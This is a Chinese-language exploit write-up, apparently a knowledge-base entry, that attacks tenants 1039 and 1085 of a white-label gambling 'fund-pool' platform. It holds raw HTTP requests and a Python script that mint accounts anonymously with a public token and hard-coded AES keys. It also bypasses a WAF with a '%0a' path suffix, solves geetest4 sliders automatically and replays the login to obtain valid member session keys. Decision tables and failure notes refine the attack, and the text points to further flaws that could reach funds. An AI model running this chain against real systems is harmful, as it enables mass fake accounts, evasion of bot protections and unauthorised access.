# 白标资金盘 1039 / 1085：匿名铸号 → 1124 geetest4 自动化 → 重放登录取真实会员会话

## 0. 本条与同族条目的定位（先看，避免重复劳动）

| 条目 | 端点 | 关键差异 |
|---|---|---|
| kb 786 | `agent/promote/batchCreateAccount`（132/1695/3238） | 匿名铸号成立，但滑块过关后仍 **1131**，会话不可得 |
| kb 790 | 同上（658/187） | 该两户 `agent/login` **无验证码**，直接签发会话 |
| kb 655 | `geetest/validate/v4`（101） | 只记滑块自动化可解除 1124 前置 |
| **本条** | 同上（**1039 / 1085**） | 登录侧**有** 1124 geetest4，但**自动化解出后会话真的签发**（不是 1131） |

> 关键增量：`1124` 只是"要过人机验证"，**不等于链条到此为止**。
> 同平台不同租户在滑块通过后的表现分化：有的发 `code=1131 Network abnormality` 不签会话
> （132/1695/3238），有的直接签 `session_key`（本条 1039/1085）。必须逐户实测，不可互推。

## 1. 前置条件

1. `/hall` 前缀可达（源站 IP 直连或同 IP 落地域）。
   有系统代理必须 `curl --noproxy '*'` / `requests.trust_env=False`，否则代理页造出假 200。
2. 站点头 `siteCode: <租户号>` + `currency: <该户启用币种>`（1039=USDT，1085=CNY）。
   币种不对回 `410099 / currency closed`，别误判成已修复。
3. **公开 staticToken**：匿名 `GET /hall/api/gohal/getSysInfo?os_type=4` 的 `data.token`
   （各租户前端 bundle 内联，平台级共享，**不是用户凭据**）。同族平台值示例：
   `b2e3d672-9d88-47a7-81b4-9d7ffc62054f`。
4. 固定信封：`k1 = md5(token + md5hex(token))[2:18]`，`IV = 5421698523412578`，
   AES-128-CBC + zeroPad，密文整体 base64。同族平台该 key 常为 `46233ef7d5e864a0`。
5. 能跑 headless 浏览器解 geetest4 滑块（playwright + chromium，gap-slide 空白列候选法）。
6. **不需要**真实账号、手机号、实名或任何登录态。

## 2. 复现步骤

### 2.1 匿名批量建号

```http
POST /hall/api/agent/promote/batchCreateAccount HTTP/1.1
Host: <TARGET>
siteCode: 1039
currency: USDT
token: <PUBLIC_STATIC_TOKEN>
x-version: 9
x-data-mode: chipher
Content-Type: text/plain

<base64(AES-128-CBC(k1, IV, zeroPad({
  "accountType": 2,
  "list": [{"username": "<MINTED_USER>", "password": "<MINTED_PASS>"}],
  "time": <epoch秒>
})))>
```

判据回显（200 / 216B）：

```json
{"code":1,"msg":"返回成功","data":{"succeedList":[{"username":"<MINTED_USER>","password":"<MINTED_PASS>"}],"failedList":null}}
```

`succeedList` 回账号与口令即真实落库。1085 户把 `siteCode` 换 1085、`currency` 换 CNY 同形态。

### 2.2 触发登录侧 1124（geetest4 前置门）

```http
POST /hall/api/member/agent/login%0a HTTP/1.1
Host: <TARGET>
data-is-agent-pc: 1
siteCode: 1039
currency: USDT
token: <PUBLIC_STATIC_TOKEN>
x-version: 9
x-data-mode: chipher
Content-Type: text/plain

<base64(AES-128-CBC(k1, IV, zeroPad({
  "domain": "https://<TARGET>", "clientType": 5, "loginType": 1,
  "loginId": "<uuid>", "deviceHash": "<md5>",
  "os_type": 4, "deviceOsType": 4, "deviceModel": "Windows Chrome",
  "platformType": "1001", "operationId": 0, "pkgId": 1, "fromClub": 3,
  "networkType": "4g", "version": 9,
  "username": "<MINTED_USER>", "userpass": "<MINTED_PASS>"
})))>
```

回显（200 / 94B）——`msg` 里就是 captcha_id：

```json
{"errorCode":41031124,"code":1124,"msg":"cff289689d0273ca771b5c1ef63dc8db"}
```

> 路径尾部 `%0a` 是绕边缘「POST + 敏感精确路径」403 规则的既有手法（kb 636）。

### 2.3 滑块自动求解 + 提交票据

用 playwright 打开该租户登录页，按 gap-slide 空白列候选法求出缺口位移，
让极验生成 `lot_number / captcha_output / pass_token / gen_time`，然后：

```http
POST /hall/api/member/geetest/validate/v4 HTTP/1.1
Host: <TARGET>
siteCode: 1039
currency: USDT
x-data-mode: plain
Content-Type: application/json

{"lot_number":"<solve>","captcha_output":"<solve>","pass_token":"<solve>",
 "gen_time":"<solve>","captcha_id":"cff289689d0273ca771b5c1ef63dc8db",
 "mode":0,"account":"<lot_number>","referer":"https://<TARGET>/"}
```

期望（200 / 88B）：`{"code":1,"msg":"返回成功"}`

### 2.4 重放登录，取会话（关键一步）

**原样重发 2.2 的同一条请求**（body 不变，票据一次性已消费）：

```json
{"code":1,"msg":"返回成功","data":{
  "session_key":"<REDACTED>","username":925962283,
  "account_type":2,"currency":"USDT"}}
```

`session_key` 即完整会员会话凭证，后续请求的 `token:` 头直接填它。
（1085 同法：200/3308B code=1，session_key 签发，username=618752147，account_type=2。）

### 2.5 会话可用性 / 身份坐实

用 `kuid = md5(session_key + uid)[:16]` 信封，带 `x-object-id: {"uid":"<uid>"}`：

```http
POST /hall/api/active/rechargeFund/currentPeriodReward/get HTTP/1.1
Host: <TARGET>
siteCode: 1039
currency: USDT
token: <SESSION_KEY>
x-object-id: {"uid":"<uid>"}
x-version: 9
x-data-mode: chipher
Content-Type: text/plain

<base64(AES-128-CBC(kuid, IV, zeroPad({})))>
```

回显（200 / 1408B）：

```json
{"code":1,"data":{"username":"<MINTED_USER>","useridx":<uid>,
 "account_type":2,"fund_amount":0,"receive_log_id":0}}
```

明文回 `username` = 自铸账号，会话有效且身份可读回。

### 2.6 一键骨架

```python
import base64, hashlib, json, time, requests
from Crypto.Cipher import AES

HOST, SITE, CUR = "https://<TARGET>", "1039", "USDT"
TOKEN = "<PUBLIC_STATIC_TOKEN>"          # getSysInfo 的 data.token，公开值
IV = b"5421698523412578"

s = requests.Session(); s.trust_env = False; s.verify = False

def k1(tok):
    return hashlib.md5((tok + hashlib.md5(tok.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()
def enc(obj, key):
    raw = json.dumps(obj, separators=(",", ":")).encode()
    raw += b"\x00" * ((16 - len(raw) % 16) % 16)
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(raw)).decode()

H = {"siteCode": SITE, "currency": CUR, "token": TOKEN,
     "x-data-mode": "chipher", "x-version": "9", "Content-Type": "text/plain"}

u, p = "testmint01", "Test123456"
body = enc({"accountType": 2, "list": [{"username": u, "password": p}],
            "time": int(time.time())}, k1(TOKEN))
print(s.post(f"{HOST}/hall/api/agent/promote/batchCreateAccount", headers=H, data=body).text)
# → code=1 + succeedList

login = {"domain": HOST, "clientType": 5, "loginType": 1,
         "loginId": "00000000-0000-0000-0000-000000000000",
         "deviceHash": hashlib.md5(b"dev").hexdigest(),
         "os_type": 4, "deviceOsType": 4, "deviceModel": "Windows Chrome",
         "platformType": "1001", "operationId": 0, "pkgId": 1, "fromClub": 3,
         "networkType": "4g", "version": 9, "username": u, "userpass": p}
HL = dict(H); HL["data-is-agent-pc"] = "1"
r = s.post(f"{HOST}/hall/api/member/agent/login%0a", headers=HL, data=enc(login, k1(TOKEN)))
print(r.text)   # → code=1124，msg=captcha_id

# ... playwright 解滑块 → POST /hall/api/member/geetest/validate/v4 (plain) 取 code=1 ...
# 然后原样重放上面这条 login（同一 body），预期拿到 session_key
```

## 3. 判据

| 现象 | 结论 |
|---|---|
| batchCreateAccount 200 + `code=1` + `succeedList[{username,password}]` | 匿名建号成立，账号已落库 |
| agent/login%0a 200/94B + `code=1124` + msg 为一串 md5 | 命中 geetest4 前置门，captcha_id 就在 msg 里 |
| validate/v4 200 + `code=1` | 滑块票据被服务端接受（自动化非伪造） |
| 重放 login → 200/3308B + `code=1` + `session_key` + `account_type=2` | **完整闭环：绕过人机验证取得真实会员会话** |
| 重放 login → `code=1131` / `ec=41031131` Network abnormality | 该户风控拦在签发前，会话不可得（132/1695/3238 即此），链断 |
| `code=0, errorCode=41060, "Packet analysis error"` | 信封键选错（用了 kuid），不是无权限；换回 k1 |
| `code=1125` + icon 参数 | 该户是 icon 型极验，不是 slide，需另写求解 |
| HTTP 403 + 13B "403 forbidden" | 边缘 WAF 规则；加 `x-version: 9` 或路径尾部 `%0a` |
| 返回 HTML / SPA 外壳 | 命中代理页或 nginx 兜底：`--noproxy '*'` / `trust_env=False`，核对 Host/SNI |
| `410099` / currency closed | `currency` 头与该租户不符 |
| 会话可用但 gold/fund 全 0 | 不是接口坏，是新铸号无余额（见 §5） |

## 4. 常见失败原因

1. **把 1124 当成"链走到头"**：本类目标里 1124 之后有两种分叉（1131 拦截 / 直接发会话），
   必须由滑块通过后重放登录的**实际回显**判定，不要跨租户套用 kb 786 的结论。
2. **滑块票据重放方式错**：票据一次性，必须"原样重放同一条 login 请求体"；
   重新构造 body（换 loginId/deviceHash/time）可能被拒。
3. **信封键选错**：无会话资源用 `kuid` → 41060。正确是 k1。
4. 把公开 staticToken 当用户会话：它直接填 `token` 头即可，不需要先注册/登录。
5. 漏 `data-is-agent-pc: 1` → 落到会员侧逻辑而非代理侧。
6. 走系统代理 → 假 200（本类目标第一大误判源）。
7. 打的是 CDN 而非源站 → 9110 Access Restricted；先直连源站 IP（`curl -k` / `verify=False`）。

## 5. 影响边界（别夸大）

- **成立**：匿名无限建号（真实落库）；完全绕过注册与登录的人机验证；
  批量取得**可用会员会话**（`account_type=2`），身份由 `rechargeFund` 明文回 `username` 坐实。
- **不成立**：本轮会话下 `/hall/api/gameCenter/gold` 回 `{"game_gold":0,"bonus":"0","totalGold":"0"}`，
  `rechargeFund` 的 `fund_amount=0` / `receive_log_id=0`，发奖族全空 ——
  **未取得余额，未产生任何资金动作**。新铸号是零余额普通会员，不含代理/加款/改址/提现权限。
- 想推到资金面，需另找角色提升或同族已确认的出金绑定（bindCrypto）、转账确认（transferConfirm）
  类缺陷，本缺陷本身只到"批量可用会员身份"。
- 复现纪律：每户只建 1 个账号证明即可，不要往生产库批量塞数据。

## 6. 关联

- kb 786：同端点、租户 132/1695/3238，滑块过后 1131，会话不可得 —— 与本条构成关键对照。
- kb 790：同端点 + agent/login 链，租户 658/187 该户免验证码直接发会话。
- kb 655：geetest4 滑块自动化 / validate/v4 的通用手法。
- kb 758：`member/register%0a` 注册侧 1124 绕过铸号。
- kb 636：路径尾部 `%0a` 绕边缘 POST 规则。